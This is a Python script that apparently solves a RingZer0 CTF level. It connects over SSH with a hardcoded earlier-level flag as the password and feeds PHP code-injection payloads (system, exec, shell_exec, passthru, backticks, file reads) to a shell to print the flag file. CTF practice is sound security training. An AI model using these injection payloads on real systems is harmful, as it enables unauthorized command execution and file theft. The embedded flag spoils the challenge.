#!/usr/bin/env python3
import re
import sys
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10224
USER = "level2"
PASSWORD = "FLAG-sW66QEY4y6724723c7w1i0oMt179E75y"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_{}@!#$%^&*().,+=:/?<>~-]+")


def read_until(chan, markers, timeout=4.0):
    end = time.time() + timeout
    data = b""
    while time.time() < end:
        if chan.recv_ready():
            chunk = chan.recv(4096)
            if not chunk:
                break
            data += chunk
            text = data.decode("utf-8", errors="replace")
            if any(m in text for m in markers):
                return text
        else:
            time.sleep(0.05)
    return data.decode("utf-8", errors="replace")


def main():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=10,
    )
    chan = client.invoke_shell(width=160, height=40)
    banner = read_until(chan, [">", "$", "php"], timeout=5)
    print("=== BANNER ===")
    print(banner)

    payloads = [
        "1+1",
        "phpversion()",
        "getcwd()",
        "__DIR__",
        "scandir('.')",
        "scandir('/home/level2')",
        "file_get_contents('/home/level2/flag.txt')",
        "readfile('/home/level2/flag.txt')",
        "highlight_file('/home/level2/flag.txt')",
        "`cat /home/level2/flag.txt`",
        "system('cat /home/level2/flag.txt')",
        "exec('cat /home/level2/flag.txt')",
        "shell_exec('cat /home/level2/flag.txt')",
        "passthru('cat /home/level2/flag.txt')",
        "glob('/home/level2/*')",
        "fopen('/home/level2/flag.txt','r')",
    ]
    found = []
    for payload in payloads:
        print(f"=== TRY {payload!r} ===")
        chan.send(payload + "\n")
        out = read_until(chan, [">", "$", "php"], timeout=3)
        print(out)
        found.extend(FLAG_RE.findall(out))
    client.close()
    if found:
        print("FLAGS=" + ",".join(sorted(set(found))))
        return 0
    return 1


if __name__ == "__main__":
    sys.exit(main())
